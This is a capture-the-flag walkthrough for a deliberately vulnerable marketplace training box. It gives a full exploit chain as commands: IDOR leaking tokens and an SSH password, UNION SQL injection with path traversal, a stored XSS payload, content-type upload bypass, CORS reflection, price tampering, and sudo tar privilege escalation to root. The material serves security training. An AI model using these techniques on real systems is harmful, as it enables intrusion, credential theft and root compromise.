# Build Four: The Marketplace Pivot — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation, and cross-checked all 10
flag values against the platform's HMAC formula. **No bugs found;
nothing changed.**

## Full verified chain

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-master-marketplacepivot:latest
```

**Flag 1** — info disclosure straight into IDOR (undocumented
refresher of Builds One-Three's bug classes):
```
curl http://<host>:5000/api/account/2
# -> leaks admin_token, seller_token, and pivot_svc's SSH password
```

**Flag 2** — SQLi (UNION) leaks a stored path, chained into path
traversal:
```
curl -G http://<host>:5000/search-listings --data-urlencode \
  "q=%zzz' UNION SELECT 999,path,path FROM seller_exports-- "
curl "http://<host>:5000/download?file=/app/data/seller_payout_notes.txt"   # Flag 2
```

**Flag 3** — stored XSS whose exfil target only exists after a
CSRF-able, frameable admin "verify seller" action runs:
```
curl "http://<host>:5000/admin/verify-seller?seller_id=1" -b "admin_token=marketplace-admin-review-7e1c"
curl -X POST http://<host>:5000/product/1/review \
  --data-urlencode "author=attacker" \
  --data-urlencode "body=<script>document.getElementById('exfil-slot').textContent=(document.getElementById('admin-secret')||{}).textContent||'none';</script>"
curl -X POST http://<host>:5000/admin/run-review-bot -b "admin_token=marketplace-admin-review-7e1c" -d "product_id=1"
curl http://<host>:5000/admin/bot-result -b "admin_token=marketplace-admin-review-7e1c"   # Flag 3
```

**Flag 4** — file upload accepted on claimed Content-Type alone, no
real content inspection, then served back as live HTML:
```
printf '<html><body>not an image</body></html>' > fake.png
curl -F "image=@fake.png;type=image/png" http://<host>:5000/seller/1/upload-image
curl http://<host>:5000/uploads/seller_1_fake.png   # Flag 4
```

**Flag 5** — reflected-Origin, credentials-true CORS on a
cookie-authenticated seller endpoint:
```
curl http://<host>:5000/api/seller/dashboard -b "seller_token=seller-mara-boutique-sess-4b2a" -H "Origin: http://evil.example" -D -
# -> Access-Control-Allow-Origin reflects evil.example, Allow-Credentials: true
curl http://<host>:5000/api/seller/dashboard -b "seller_token=seller-mara-boutique-sess-4b2a"   # Flag 5
```

**Flag 6** — checkout trusts client-submitted price/qty with no
catalog lookup; a negative quantity produces a negative total:
```
curl -X POST http://<host>:5000/checkout -H "Content-Type: application/json" \
  -d '{"items":[{"price": 29.00, "qty": -100}]}'   # Flag 6
```

**Flags 7 & 8** — SSH in with the password leaked via Flag 1's IDOR:
```
ssh pivot_svc@<host>   # password: Pivot2022!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/tar hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/tar
```

**Flags 9 & 10** — GTFOBins `tar`, checkpoint-exec to a full root
shell:
```
sudo tar -cf /dev/null /root/root.txt --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                                # uid=0(root)
cat /var/log/palimpsest_ops.log   # Flag 9
cat /root/root.txt                # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
